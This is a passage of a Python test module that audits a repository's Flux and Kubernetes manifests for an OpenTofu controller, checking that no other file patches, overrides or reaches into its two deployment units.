"""The in-cluster pull applier (ADR 0052): every condition the ADR states about the manifests, the no-op proof
module (the working tree's and the one at the pin), and the OpenBao provision script run against a STAND-IN `bao`. No
cluster, no vault, no network. It needs the full git history: for the module at the pin, and to know that the
passphrase Job's generation, once closed, was not opened again.

THE CHECKS READ FILES; FLUX APPLIES WHAT IT BUILDS FROM THEM. So the files are a closed set (APPLIED): no field that could
change another object, and none that no check reads. That runs everywhere. Where kustomize is present, `Built` also
compares its output with what the checks read; .gitea/workflows/manifests.yaml always runs that part. `Refusals` applies
edits to a copy of the repository and demands a refusal.

A TRIPWIRE, NOT THE CONTROL. Whoever can change these files can change this one. It reads every YAML and JSON document of the
repository for what reaches into the two units, and ADR 0052 ("What the tests cannot see") lists what still gets past it. The
controls are the owner's approval of these paths (condition 6) and the admission rule on Terraform objects (condition 7).

THE STAND-IN MUST BE THE FIRST `bao` ON PATH. The test aborts before it runs anything if it is not: a real `bao`
with a real BAO_ADDR in the environment must never be reached from here. What the stand-in proves is the
script's logic (order, refusals, what is written, what never reaches an argument), not OpenBao's behaviour.
"""
import atexit
import contextlib
import functools
import hashlib
import json
import os
import posixpath
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
import urllib.parse
from pathlib import Path, PurePosixPath
from unittest import mock

import yaml

from test_registry_zot_retention import _render_config

ROOT = Path(__file__).resolve().parents[2]
REPO = ROOT  # the clone, for its history; the places below move when Refusals checks an edited copy
APPS = ROOT / "kubernetes/apps"
TREE = APPS / "tofu-controller"
PROOF = APPS / "tofu-controller-proof"
MODULE = ROOT / "kubernetes/infra/tofu-controller-proof"
NS = "tofu-controller"  # the controller
WORK = "tofu-controller-proof"  # the workspace: Terraform object, runner, state, plan, passphrase
MODULE_PATH = "kubernetes/infra/tofu-controller-proof"
JOB_PATH = "kubernetes/apps/tofu-controller-proof/openbao-provision-job.yaml"
ROOT_CA = ROOT / "ansible/roles/openbao_agent/files/ailab-root-ca.crt"
MIRROR = "registry.chifor.me/"
VERSION = "v0.17.0"
UNSET = "0" * 40
SCRIPT = "openbao-tofu-controller-provision-script"
CONTROLLER = {"app.kubernetes.io/name": NS, "app.kubernetes.io/instance": NS}
RUNNER = {"app.kubernetes.io/name": "tf-runner"}

API = {"ConfigMap": "v1", "Namespace": "v1", "ServiceAccount": "v1", "Job": "batch/v1",
       "Role": "rbac.authorization.k8s.io/v1", "RoleBinding": "rbac.authorization.k8s.io/v1",
       "NetworkPolicy": "networking.k8s.io/v1", "CiliumNetworkPolicy": "cilium.io/v2",
       "ValidatingAdmissionPolicy": "admissionregistration.k8s.io/v1",
       "ValidatingAdmissionPolicyBinding": "admissionregistration.k8s.io/v1",
       "SecretStore": "external-secrets.io/v1", "ExternalSecret": "external-secrets.io/v1",
       "GitRepository": "source.toolkit.fluxcd.io/v1", "OCIRepository": "source.toolkit.fluxcd.io/v1",
       "HelmRelease": "helm.toolkit.fluxcd.io/v2", "Kustomization": "kustomize.toolkit.fluxcd.io/v1",
       "Terraform": "infra.contrib.fluxcd.io/v1alpha2"}
#: The Job that holds the breakglass token: its spec, and its script with MAY_GENERATE taken out. Compared with nothing that
#: could change along with it. After a reviewed change the failing test prints the new value.
JOB_SHA256 = {"spec": "3e803bc206e7d57229f7316b39e7a45a930596be52fdaf5713beb27b4ceec028",
              "script": "58ba8861a63dc39c1d714cd0dd3a95d6ef0939a2984b5bc18a1245f89332e99c"}
UNIT = "interval retryInterval timeout sourceRef path prune wait suspend"
#: EVERYTHING FLUX APPLIES HERE: file -> its objects in order -> the fields each has under `spec` (or, without a spec,
#: beside its metadata). Nothing else may be there. A new file, a second document, a new kind or a new field is a review
#: decision: its line goes here, together with a check of its value below.
APPLIED = {
    "clusters/ai/tofu-controller.yaml": [("Kustomization", "flux-system", NS, UNIT)],
    "clusters/ai/tofu-controller-proof.yaml": [("Kustomization", "flux-system", WORK, UNIT + " dependsOn")],
    "tofu-controller/namespace.yaml": [("Namespace", None, NS, ""), ("Namespace", None, WORK, "")],
    "tofu-controller/rbac.yaml": [
        ("Role", NS, "tofu-controller", "rules"), ("RoleBinding", NS, "tofu-controller", "roleRef subjects"),
        ("Role", WORK, "tofu-controller", "rules"), ("RoleBinding", WORK, "tofu-controller", "roleRef subjects"),
        ("ServiceAccount", WORK, "tf-runner", ""),
        ("Role", WORK, "tf-runner", "rules"), ("RoleBinding", WORK, "tf-runner", "roleRef subjects")],
    "tofu-controller/admission.yaml": [
        ("ValidatingAdmissionPolicy", None, "tofu-controller-proof-creates", "failurePolicy matchConstraints validations"),
        ("ValidatingAdmissionPolicyBinding", None, "tofu-controller-proof-creates", "policyName validationActions")],
    "tofu-controller/approval.yaml": [
        ("ValidatingAdmissionPolicy", None, "tofu-controller-proof-approval", "failurePolicy matchConstraints validations variables"),
        ("ValidatingAdmissionPolicyBinding", None, "tofu-controller-proof-approval", "policyName validationActions")],
    "tofu-controller/networkpolicy.yaml": [
        ("NetworkPolicy", NS, "default-deny", "podSelector policyTypes"),
        ("NetworkPolicy", WORK, "default-deny", "podSelector policyTypes"),
        ("NetworkPolicy", NS, "tofu-controller", "podSelector policyTypes egress"),
        ("NetworkPolicy", WORK, "tf-runner", "podSelector policyTypes ingress egress"),
        ("CiliumNetworkPolicy", NS, "kube-apiserver-egress", "endpointSelector egress"),
        ("CiliumNetworkPolicy", WORK, "kube-apiserver-egress", "endpointSelector egress"),
        ("NetworkPolicy", "flux-system", "allow-tofu-controller-artifacts", "podSelector policyTypes ingress")],
    "tofu-controller/helmrelease.yaml": [
        ("OCIRepository", NS, "tofu-controller-chart", "interval url ref layerSelector"),
        ("HelmRelease", NS, "tofu-controller", "interval timeout chartRef install upgrade postRenderers values")],
    "tofu-controller-proof/openbao-provision-job.yaml": [
        ("ConfigMap", "openbao", SCRIPT, "data"),
        ("Job", "openbao", "openbao-tofu-controller-provision", "backoffLimit ttlSecondsAfterFinished template")],
    "tofu-controller-proof/state-encryption.yaml": [
        ("ServiceAccount", WORK, "tofu-controller-state-eso", "automountServiceAccountToken"),
        ("ConfigMap", WORK, "openbao-ca", "data"),
        ("SecretStore", WORK, "tofu-controller-state", "provider"),
        ("ExternalSecret", WORK, "tofu-controller-state-encryption", "refreshInterval secretStoreRef target data")],
    "tofu-controller-proof/source.yaml": [("GitRepository", WORK, "noop-proof", "interval url ref ignore")],
    "tofu-controller-proof/terraform.yaml": [
        ("Terraform", WORK, "noop-proof", "approvePlan suspend interval retryInterval sourceRef path storeReadablePlan "
                                          "destroyResourcesOnDeletion backendConfig serviceAccountName runnerPodTemplate")],
}


@functools.lru_cache(maxsize=None)
def parse(text):
    return tuple(d for d in yaml.safe_load_all(text) if d)


def load(path):
    return list(parse(path.read_text(encoding="utf-8")))


def tree(directory):
    """Every object of a unit, read through its kustomization.yaml, which must list every file."""
    names = yaml.safe_load((directory / "kustomization.yaml").read_text(encoding="utf-8"))["resources"]
    files = sorted(p.name for p in directory.glob("*.yaml") if p.name != "kustomization.yaml")
    assert sorted(names) == files, "%s: kustomization.yaml does not list every file" % directory.name
    return [d for n in names for d in load(directory / n)]


def one(objects, kind, name=None, namespace=None):
    found = [o for o in objects if o["kind"] == kind and name in (None, o["metadata"]["name"])
             and namespace in (None, o["metadata"].get("namespace"))]
    assert len(found) == 1, "expected one %s %s, found %d" % (kind, name, len(found))
    return found[0]


def unit(name):
    return load(APPS / "clusters/ai" / (name + ".yaml"))[0]["spec"]


def identity(o):
    return o["kind"], o["metadata"].get("namespace"), o["metadata"]["name"]


def closed(where, fields, known):
    return ["%s: %r is a field that no check reads" % (where, f) for f in sorted(set(fields) - set(known))] + [
            "%s: %r is missing" % (where, f) for f in sorted(set(known) - set(fields))]


def metadata(kind, namespace, name):
    """All labels and annotations of an object. An annotation is enough to keep it out of the cluster: kustomize drops an
    object marked config.kubernetes.io/local-config, and Flux skips one marked kustomize.toolkit.fluxcd.io/ssa: Ignore. A
    default-deny policy would still be in its file, and nowhere else."""
    labels, annotations = {"app.kubernetes.io/part-of": NS}, {}
    if kind == "Kustomization":
        labels = {}
    if kind == "Namespace":
        labels.update({"pod-security.kubernetes.io/" + mode: "restricted" for mode in ("enforce", "warn")})
        annotations = {"kustomize.toolkit.fluxcd.io/prune": "disabled"} if name == WORK else {}
    if namespace == "openbao":
        labels.update({"app.kubernetes.io/name": "openbao-tofu-controller-provision", "app.kubernetes.io/component": "bootstrap"})
        annotations = {"kustomize.toolkit.fluxcd.io/force": "enabled"} if kind == "Job" else {}
    return {part: found for part, found in (("labels", labels), ("annotations", annotations)) if found}


def two_readings(name, text):
    """Where a value is one thing for the checks (YAML 1.1: `no` is false) and another for Flux (`no` is a word)."""
    try:
        ours, theirs = ([(at, repr(v)) for d in documents if d for at, v in walk(d) if not isinstance(v, (dict, list))]
                        for documents in (parse(text), decoded(text)))
    except (yaml.YAMLError, ValueError) as error:
        return ["%s: cannot be read in one way only: %s" % (name, " ".join(str(error).split()))]
    differ = [(a, b) for a, b in zip(ours, theirs) if a != b][:1] or ours[len(theirs):][:1] or theirs[len(ours):][:1]
    return ["%s: the checks and Flux may read this differently: %s" % (name, d) for d in differ]


def shape_problems():
    """Why what Flux applies could be other, or more, than what the checks here read."""
    plain = {"apiVersion": "kustomize.config.k8s.io/v1beta1", "kind": "Kustomization"}
    problems = []
    for directory in (TREE, PROOF):
        where = directory.name + "/kustomization.yaml"
        built, = load(directory / "kustomization.yaml")
        problems += closed(where, built, {*plain, "resources"})  # no patches, images, components, generators, ...
        problems += ["%s: %s is %r" % (where, k, built.get(k)) for k, v in plain.items() if built.get(k) != v]
        files = {p.relative_to(APPS).as_posix() for p in directory.rglob("*") if p.is_file()} - {where}
        problems += ["%s: a file that no check reads" % name for name in sorted(files - set(APPLIED))]
    for name in (*APPLIED, "tofu-controller/kustomization.yaml", "tofu-controller-proof/kustomization.yaml"):
        problems += two_readings(name, (APPS / name).read_text(encoding="utf-8"))
    for name, expected in APPLIED.items():
        objects = load(APPS / name)
        found, known = [identity(o) for o in objects], [e[:3] for e in expected]
        if found != known:
            problems.append("%s: holds %s, and the checks read %s" % (name, found, known))
            continue
        for o, (kind, namespace, title, fields) in zip(objects, expected):
            where = "%s: %s %s" % (name, kind, title)
            if o["apiVersion"] != API[kind]:
                problems.append("%s: apiVersion is %s" % (where, o["apiVersion"]))
            for part in ("labels", "annotations"):
                if o["metadata"].get(part) != metadata(kind, namespace, title).get(part):
                    problems.append("%s: its %s are %s" % (where, part, o["metadata"].get(part)))
            problems += closed(where + ": metadata", o["metadata"], {"name", *({"namespace"} if namespace else ()),
                                                                     *metadata(kind, namespace, title)})
            beside = set(o) - {"apiVersion", "kind", "metadata"}
            problems += closed(where, o["spec"] if beside == {"spec"} else beside, fields.split())
    return problems


CLUSTER = "kubernetes/apps/clusters/ai/"
#: What only this applier has: the names of its namespaces, accounts and images, the API group, resource and kind of its
#: objects, and the field that approves.
NAMED = re.compile(r"tofu-controller|tf-runner|infra\.contrib\.fluxcd\.io|\bterraforms\b|approvePlan|^(.*/)?Terraform$")
#: YAML files outside the units that name it all the same. Nothing applies them, and they may hold no Kubernetes object.
NAME_IT = {
    ".gitea/workflows/manifests.yaml": "runs `Built`",
    "ansible/roles/pr_reviewer/defaults/main.yml": "lists the paths that need the owner's approval",
    ".gitea/workflows/relay-agent-applier-upstream.yaml": "verifies the images and the chart (condition 9)",
    ".gitea/workflows/relay-agent-site-render.yaml": "runs when the controller changes that the second applier copies",
    ".gitea/workflows/relay-agent-offline-check.yaml": "the same",
    ".gitea/workflows/relay-agent-path-of-merges.yaml": "the same",
    ".gitea/workflows/relay-agent-guards.yaml": "runs when one of the two units changes: it measures them against the guards",
}
#: THE SECOND APPLIER, a reviewed change of its own: the Relay agent's (docs/runbooks/relay-agent-applier.md). It has its
#: own controllers, namespaces, accounts and workspaces, and scripts/tests/test_relay_agent_iac_manifests.py holds them. So
#: its files may name the software and the kind of its objects. What is THIS applier's stays closed to them: `reaches_ours`.
#: A new file that names the applier is a line here, and so a review decision. The first is a directory, the others are files.
SECOND = ("kubernetes/apps/relay-agent-iac/", CLUSTER + "relay-agent-iac.yaml", CLUSTER + "relay-agent-iac-sdn.yaml",
          "kubernetes/apps/relay-agent-guards/guards.yaml",
          "kubernetes/apps/relay-agent-jobs/rbac.yaml", "kubernetes/apps/relay-agent-jobs/relay_agent_vm_job.py")
#: What its workspaces plan from: this repository at one commit. No Flux unit applies anything from it.
SECOND_SOURCE = "kubernetes/apps/relay-agent-iac/source/source.yaml"
#: What its Flux units are read from: the same branch as the parent, but only with the forge's signature. A unit is judged by
#: its path here, whichever source it names.
SECOND_VERIFIED = "kubernetes/apps/relay-agent-source/source.yaml"
#: And where that commit is written into it, by a replacement.
SECOND_PIN = ("kubernetes/apps/relay-agent-iac/source/kustomization.yaml",)
#: This applier's own namespaces, accounts, workspace and directories, wherever they stand in a text ...
OURS = re.compile(
    r"tofu-controller-proof|noop-proof|serviceaccounts?:tofu-controller\b|kubernetes/apps/tofu-controller"
    # its first namespace inside a longer text: an option of a command, a comparison, a line of YAML or JSON, a name in DNS
    r"|(?:-n|--namespace)[\s=,'\"]*tofu-controller(?![\w-])|(?i:namespace)['\"]?\s*(?:[=!]?=|:)\s*['\"]?tofu-controller(?![\w-])"
    r"|(?i:namespace)\s+in\s*\[[^]]*['\"]tofu-controller['\"]|\.tofu-controller\.svc")
#: ... but for one list, which protects them: the rule over Flux units names the three that come before the verified source, so
#: that only a commit changes one of them, and only to its own tree (kubernetes/apps/relay-agent-guards, `ours` and `verified`).
PROTECTS = ("kubernetes/apps/relay-agent-guards/guards.yaml", "'relay-agent-source', 'tofu-controller', 'tofu-controller-proof']")
#: The places where its first namespace has to be read by its bare name.
A_NAMESPACE = re.compile(r"(?i)(namespaces?|kubernetes\.io/metadata\.name|\.values)$")
#: *.yaml files that are Helm templates, so no YAML before Helm renders them. Only their raw text is searched.
TEMPLATES = {"kubernetes/apps/infrastructure/helmtest/hack/smoke-chart/templates/" + name: "the smoke chart of helmtest"
             for name in ("deployment.yaml", "service.yaml", "tests/test-connection.yaml")}
SYNC = CLUSTER + "flux-system/gotk-sync.yaml"  # the parent unit and its source
UNITS = ("/kubernetes/apps/tofu-controller/", "/kubernetes/apps/tofu-controller-proof/")
#: Where a second applier could lay a patch over the units: their files, and the Flux units themselves (the parent's too).
ONE_APPLIER = (*UNITS, "/" + CLUSTER)
#: The directories from which a unit would do that, as `rooted` writes them.
HOLDERS = ("/kubernetes/", "/kubernetes/apps/", "/kubernetes/apps/clusters/", "/" + CLUSTER, "/" + CLUSTER + "flux-system/")
THIS_REPOSITORY = "cchifor/ailab"
#: What Flux acts on. An object that is turned into one, or a change of one, is made after every check of its file.
FLUX_KINDS = ("Kustomization", "HelmRelease", "GitRepository", "OCIRepository", "Bucket", "HelmRepository", "HelmChart",
              "ExternalArtifact", "ArtifactGenerator")
#: What says which object an object is, as a JSON pointer in a patch.
IDENTITY = ("", "/kind", "/apiVersion", "/metadata", "/metadata/name", "/metadata/namespace")
EVERYONE = ("system:serviceaccounts", "system:authenticated")  # groups that the applier's accounts are in
KUSTOMIZATIONS = ("kustomization.yaml", "kustomization.yml", "Kustomization")
#: The patches of clusters/ai/flux-system/kustomization.yaml, whole: kustomize-controller refuses remote bases, and
#: crd-controller-flux-system loses the ServiceAccounts of three controllers that are not installed. Neither target
#: is the parent unit or one of the two units; any other patch, or another target, is a review of this file.
FLUX_SYSTEM_PATCHES = [
    {"target": {"kind": "Deployment", "name": "kustomize-controller"},
     "patch": "- op: test\n  path: /spec/template/spec/containers/0/name\n  value: manager\n"
              "- op: add\n  path: /spec/template/spec/containers/0/args/-\n  value: --no-remote-bases=true\n"},
    {"target": {"kind": "ClusterRoleBinding", "name": "crd-controller-flux-system"},
     "patch": "- op: test\n  path: /subjects/6\n"
              "  value: {kind: ServiceAccount, name: source-watcher, namespace: flux-system}\n"
              "- op: test\n  path: /subjects/5\n"
              "  value: {kind: ServiceAccount, name: image-automation-controller, namespace: flux-system}\n"
              "- op: test\n  path: /subjects/4\n"
              "  value: {kind: ServiceAccount, name: image-reflector-controller, namespace: flux-system}\n"
              "- op: remove\n  path: /subjects/6\n- op: remove\n  path: /subjects/5\n- op: remove\n  path: /subjects/4\n"},
]
#: The fields of a kustomization that name files or directories with objects or patches in them.
BUILDS_FROM = ("resources", "bases", "components", "crds", "generators", "transformers", "validators", "configurations",
               "patches", "patchesstrategicmerge", "patchesjson6902", "replacements", "openapi")


class Text(getattr(yaml, "CSafeLoader", yaml.SafeLoader)):
    """YAML with nothing left to a parser's taste. PyYAML follows YAML 1.1, and Flux's parsers do not quite. Here everything
    is a string but what JSON also has (and 0555, which all read alike), `<<` is a key like another, a tag that nobody knows
    changes nothing, and a repeated key is an error."""
    yaml_implicit_resolvers = {}

    def construct_mapping(self, node, deep=False):
        found = super().construct_mapping(node, deep)
        if len(found) != len(node.value):
            raise RepeatedKey("a repeated key in the mapping at line %d" % (node.start_mark.line + 1))
        return found

    def construct_untagged(self, node):
        if isinstance(node, yaml.ScalarNode):
            return node.value
        return (self.construct_mapping if isinstance(node, yaml.MappingNode) else self.construct_sequence)(node, deep=True)


class RepeatedKey(ValueError):
    pass


Text.yaml_constructors = {tag: make for tag, make in yaml.SafeLoader.yaml_constructors.items()
                          if tag and tag.rpartition(":")[2] in ("map", "seq", "str", "null", "bool", "int", "float")}
Text.add_constructor("tag:yaml.org,2002:binary",
                     lambda loader, node: loader.construct_yaml_binary(node).decode(errors="replace"))
Text.add_constructor(None, Text.construct_untagged)
for _tag, _form, _first in (("null", "null|~|", ["n", "~", ""]), ("bool", "true|false", "tf"),
                            ("int", "-?(0[0-7]*|[1-9][0-9]*)", "-0123456789"),
                            ("float", r"-?(0|[1-9][0-9]*)(\.[0-9]+)?(e[-+]?[0-9]+)?", "-0123456789")):
    Text.add_implicit_resolver("tag:yaml.org,2002:" + _tag, re.compile("^(?:%s)$" % _form), _first)


def decoded(text):
    """The documents of a YAML or JSON text. An escape, a folded line, an anchor or `!!binary` hides nothing any more."""
    def unique(pairs):
        if len(dict(pairs)) != len(pairs):
            raise RepeatedKey("a repeated key in a JSON object")
        return dict(pairs)

    if text.lstrip()[:1] in ("{", "["):
        with contextlib.suppress(json.JSONDecodeError):  # else it is YAML in flow style, or several documents
            return [json.loads(text, object_pairs_hook=unique)]
    return list(yaml.load_all(text, Text))


def walk(value, at=""):
    """(place, value) for all there is in a document, also inside a string that is YAML itself: a patch, a chart's values."""
    yield at, value
    if isinstance(value, dict):
        for key, inner in value.items():
            yield at, key
            yield from walk(inner, "%s.%s" % (at, key))
    elif isinstance(value, list):
        for inner in value:
            yield from walk(inner, at)
    elif isinstance(value, str) and re.search(r"[\\\n{\[]|!!", value):
        try:
            documents = decoded(value)
        except yaml.YAMLError:
            return  # a script, a template or prose; `value` itself was yielded
        for inner in documents:
            if isinstance(inner, (dict, list)):
                yield from walk(inner, at)


def type_of(value):
    return value.get("kind") if isinstance(value, dict) else None


def rooted(path):
    """A path as Flux resolves it, from the root of the repository: `./a//b/../c` is `/a/c/`."""
    return posixpath.normpath("/" + str(path).lstrip("/")).rstrip("/") + "/"


def bound_elsewhere(rule):
    """Does a rule of a cluster-wide Cilium policy hold for the pods of other namespaces only?"""
    if "nodeSelector" in rule and "endpointSelector" not in rule:
        return True  # a rule for the nodes themselves
    ours = [metadata("Namespace", None, name)["labels"] for name in (NS, WORK)]
    selector = rule.get("endpointSelector") if isinstance(rule.get("endpointSelector"), dict) else {}
    for key, value in (selector.get("matchLabels") or {}).items():
        key = key.removeprefix("k8s:")
        if key == "io.kubernetes.pod.namespace":  # NAMED refuses ours
            return True
        label = key.removeprefix("io.cilium.k8s.namespace.labels.")
        if label != key and all(labels.get(label) != value for labels in ours):
            return True
    # Or by exclusion, for a rule that must hold in every namespace but some (nibe-operator/heat-pump-egress.yaml denies
    # one address to all but `nibe`): a term that refuses BOTH of ours by name. Every term of a selector has to hold, so
    # such a rule can never select a pod of either; a term that leaves out one of them is no exclusion.
    return any(map(excludes_ours, selector.get("matchExpressions") or ()))


def excludes_ours(term):
    """Is TERM of an endpoint selector `the pod's namespace NotIn [...]`, with both of the applier's namespaces in it?"""
    return (isinstance(term, dict) and str(term.get("key", "")).removeprefix("k8s:") == "io.kubernetes.pod.namespace"
            and term.get("operator") == "NotIn" and isinstance(term.get("values"), list) and {NS, WORK} <= set(term["values"]))


#: The one place where a file outside the units may name the applier's namespaces: in the values of an endpoint selector's
#: term that excludes both (`excludes_ours`), at the top of a cluster-wide Cilium policy. There the names keep it off them.
EXCLUDING = (".spec.endpointSelector.matchExpressions.values", ".specs.endpointSelector.matchExpressions.values")


def names_ours_to_exclude(document, at, value):
    """Does VALUE, at AT in DOCUMENT, name one of the applier's namespaces only to exclude both? Every term at that place that
    holds it must be such an exclusion: a term that selects them by name is the opposite."""
    if type_of(document) != "CiliumClusterwideNetworkPolicy" or value not in (NS, WORK) or at not in EXCLUDING:
        return False
    rules = [document.get("spec")] if at.startswith(".spec.") else document.get("specs")
    terms = [term for rule in (rules if isinstance(rules, list) else ()) if isinstance(rule, dict)
             and isinstance(rule.get("endpointSelector"), dict)
             for term in rule["endpointSelector"].get("matchExpressions") or ()
             if isinstance(term, dict) and isinstance(term.get("values"), list) and value in term["values"]]
    return bool(terms) and all(map(excludes_ours, terms))


def of_this_repository(url):
    """Does a source read this repository? git and the forges read `//`, `/./`, `%61` and a `?` or `#` part away."""
    url = urllib.parse.unquote(re.split(r"[?#]", str(url).strip(), maxsplit=1)[0]).lower()
    path = re.sub(r"^[a-z+]+://[^/]*", "", url) if "://" in url else url.partition(":")[2] or url
    return posixpath.normpath("/" + path.lstrip("/")).removesuffix(".git").endswith("/" + THIS_REPOSITORY)


def in_any_case(value):
    """The keys of a kustomization as kustomize reads them, which is in any case. Two that differ in nothing else: both."""
    keys = {}
    for key, inner in value.items():
        keys.setdefault(str(key).lower(), []).append(inner)
    return keys


def selects_flux(selector):
    """Can the target of a patch or a replacement be a Flux object? kustomize reads the kind as a regular expression of Go, and
    no kind as every one. Python reads some of them otherwise, so whatever is not a plain name can be a Flux kind."""
    kinds = in_any_case(selector).get("kind") or [""]
    return any(kind in FLUX_KINDS or not re.fullmatch("[A-Za-z0-9]+", str(kind or "")) for kind in kinds)


def rewrites(name, value):
    """Why a kustomization, a Flux unit or a policy outside the parent unit could make a Flux object out of another, or change
    one: the object is then not the one whose file was read."""
    found, keys = [], in_any_case(value)
    targets, selects = ([v for v in keys.get(f, ()) if isinstance(v, dict)] for f in ("target", "select"))
    only_read = (("path", "test"), ("from", "copy"))  # what an operation compares, and what it copies from
    if "op" in value and any(str(value[f]).rstrip("/") in IDENTITY and (f, value["op"]) not in only_read for f in ("path", "from") if f in value):
        found.append("a patch that changes which object an object is")
    if any(keys.get("allownamechange", ())) or any(keys.get("allowkindchange", ())):
        found.append("a patch that may change which object an object is")
    if {"patch", "path"} & set(keys) and any(selects_flux(target) for target in targets):
        found.append("a patch of a Flux object")
    if selects:
        if any(selects_flux(select) for select in selects) and name not in SECOND_PIN:
            found.append("a replacement in a Flux object")
        if any(str(f).strip("[]") in ("kind", "apiVersion") for paths in keys.get("fieldpaths", ()) for f in paths or ()):  # another name alone is harmless
            found.append("a replacement that changes the kind of an object")
    if type_of(value) == "Kustomization" and value.get("name") == "flux-system":
        found.append("a selector of the parent Kustomization")
    return found


def flux_unit_like(value):
    """A Flux Kustomization, or a part of one that something merges into it. kustomize's own is of another group."""
    group = str(value.get("apiVersion") or "")
    return type_of(value) == "Kustomization" and not group.startswith("kustomize.config.k8s.io/") and (
        "toolkit.fluxcd.io" in group or "spec" in value)


def names_it(name, at, text):
    """Does TEXT, which stands at AT in the file NAME, name the applier? In a file of the second one: does it reach ours?"""
    if name.startswith(SECOND[0]) or name in SECOND[1:]:
        text = text.replace(PROTECTS[1], "") if name == PROTECTS[0] else text
        return bool(OURS.search(text) or text in (NS, WORK) and A_NAMESPACE.search(at))
    return bool(NAMED.search(text))


def raw_problems(name, raw):
    return ["%s:%d: names the applier from outside its units" % (name, number)
            for number, line in enumerate(raw.decode(errors="replace").splitlines(), 1)
            if names_it(name, "", line) and not line.lstrip().startswith("#")]


@functools.lru_cache(maxsize=None)
def document_problems(name, raw):
    """Why a YAML or JSON file outside the two units reaches into them, whoever applies it and however it is written."""
    try:
        found = [(document, at, value) for document in decoded(raw.decode()) for at, value in walk(document)]
    except (yaml.YAMLError, ValueError, RecursionError) as error:
        if name in TEMPLATES:
            return raw_problems(name, raw)
        return ["%s: cannot be read, so nobody knows what it holds: %s" % (name, " ".join(str(error).split()))]
    if name in NAME_IT:
        return ["%s: holds a Kubernetes object, and may name the applier" % name
                for _, _, value in found if isinstance(value, dict) and {"apiVersion", "kind"} <= set(value)]
    problems = []
    for document, at, value in found:
        def problem(text):
            problems.append("%s: %s: %s" % (name, at.lstrip(".") or "top", text))

        if isinstance(value, str):
            if names_it(name, at, value) and not names_ours_to_exclude(document, at, value):
                problem("%r names the applier from outside its units" % value[:200])
            if value in EVERYONE:
                problem("%r includes the applier's accounts" % value)
            if "/" in value and rooted(value) in HOLDERS and (name, at) != (SYNC, ".spec.path"):
                problem("%r is a directory with the two units in it" % value)
            if value.startswith("ENC["):  # anyone can encrypt for Flux, and Flux decrypts any field of any object
                kind = type_of(document)
                if not (at.startswith((".data.", ".stringData.", ".sops.")) if kind == "Secret"
                        else name.startswith("ansible/secrets/") and not kind):
                    problem("an encrypted value outside the data of a Secret")
        elif isinstance(value, list) and any(a in ("-n", "--namespace") and b == NS for a, b in zip(value, value[1:])):
            problem("%r names the applier from outside its units" % NS)  # an option and its value, one item each
        elif isinstance(value, dict) and not name.startswith(CLUSTER + "flux-system/") and rewrites(name, value):
            for why in rewrites(name, value):
                problem(why)
        elif type_of(value) == "Namespace" and (value.get("metadata") or {}).get("name") in (NS, WORK):
            problem("a second definition of the applier's namespace")
        elif type_of(value) in ("Kustomization", "GitRepository") and not (name == SYNC and value is document):
            spec, metadata_ = value.get("spec") or {}, value.get("metadata") or {}
            if flux_unit_like(value) and not name.startswith(CLUSTER):
                problem("a Flux unit outside " + CLUSTER)
            if metadata_.get("name") in (NS, WORK):
                problem("a second definition of the applier's own %s" % type_of(value))
            if metadata_.get("name") == "flux-system":  # a part of one is enough: Flux merges it into the object there is
                problem("a second definition of the parent %s" % type_of(value))
            if type_of(value) == "GitRepository":
                if of_this_repository(spec.get("url")) and name not in (SECOND_SOURCE, SECOND_VERIFIED):
                    problem("a second source of this repository")
                if "include" in spec:
                    problem("a source laid over another, so no path says what a unit applies")
            elif {"path", "sourceRef", "components", "<<"} & set(spec):
                path = rooted(spec.get("path") or "")
                for applied in (path, *(rooted(path + str(c)) for c in spec.get("components") or ())):
                    for ours in ONE_APPLIER:
                        if ours.startswith(applied) or applied.startswith(ours):
                            problem("a Flux unit at %s, which applies %s" % (applied, ours))
        elif type_of(value) == "CiliumClusterwideNetworkPolicy":
            if not all(bound_elsewhere(rule) for rule in [value.get("spec"), *(value.get("specs") or ())] if rule):
                problem("a cluster-wide policy that is not bound to other namespaces")
    return problems


@functools.lru_cache(maxsize=None)
def built_from(raw):
    """The files and directories that a kustomization names. kustomize takes its fields in any case."""
    named = []
    for fields in filter(None, decoded(raw.decode())):
        for field, entries in fields.items():
            if field.lower() in BUILDS_FROM:
                for entry in entries if isinstance(entries, list) else [entries]:
                    named += [entry] if isinstance(entry, str) else [v for k, v in entry.items() if k.lower() == "path"]
    return [name for name in named if "\n" not in name]  # with a line break it is the patch itself


def repository_files():
    """path -> git mode, for every file that is committed and every one that `git add` would take. No name is skipped."""
    tracked, new = (git(ROOT, "ls-files", "-z", *which) for which in (["--stage"], ["--others", "--exclude-standard"]))
    assert tracked.stdout and tracked.returncode == new.returncode == 0, (tracked.stderr + new.stderr).decode()
    files = {name: "100644" for name in new.stdout.decode().split("\0") if name}
    for entry in filter(None, tracked.stdout.decode().split("\0")):
        about, name = entry.split("\t", 1)
        files[name] = about.split()[0]
    return files


def outside_problems():
    """Where the rest of the repository reaches into the two units: a second Flux unit or an overlay over the same path, an
    object put beside theirs, a right or a network path given to their accounts and pods, or a patch in what applies them."""
    problems = []
    files = repository_files()
    directories = {str(parent) for name in files for parent in PurePosixPath(name).parents}
    checked = {name for name in files if is_yaml(name)} - set(NAME_IT) - set(TEMPLATES)
    own = {*("kubernetes/apps/" + name for name in APPLIED), *(u[1:] + "kustomization.yaml" for u in UNITS),
           MODULE_PATH + "/main.tf"}
    for name, mode in sorted(files.items()):
        if not mode.startswith("100"):
            problems.append("%s: a symlink or a submodule: a second name for files, which no check follows" % name)
            continue
        if name.startswith(CLUSTER) and "/" in name.removeprefix(CLUSTER) and not name.startswith(CLUSTER + "flux-system/"):
            problems.append("%s: in a subdirectory, which Flux applies too" % name)
        path = ROOT / name
        if name in own or not path.is_file():
            continue
        if not is_yaml(name):
            problems += raw_problems(name, path.read_bytes()) if name.startswith("kubernetes/") else []
            continue
        found = document_problems(name, path.read_bytes())
        problems += found
        if posixpath.basename(name) in KUSTOMIZATIONS and not any("cannot be read" in p for p in found):
            for what in built_from(path.read_bytes()):
                target = posixpath.normpath(posixpath.join(posixpath.dirname(name), what))
                if (target + "/").startswith(CLUSTER) and name != CLUSTER + "flux-system/kustomization.yaml":
                    problems.append("%s: builds from %r, which only the parent unit applies" % (name, what))
                if target not in directories | checked:
                    problems.append("%s: builds from %r, which is no YAML file or directory that is checked" % (name, what))
    # What applies the two units could rewrite them after every check of their files. (Flux generates the kustomization
    # of clusters/ai, because there is none.)
    problems += [CLUSTER + "%s: can rewrite the two units, and no check reads it" % name for name in KUSTOMIZATIONS
                 if CLUSTER + name in files]
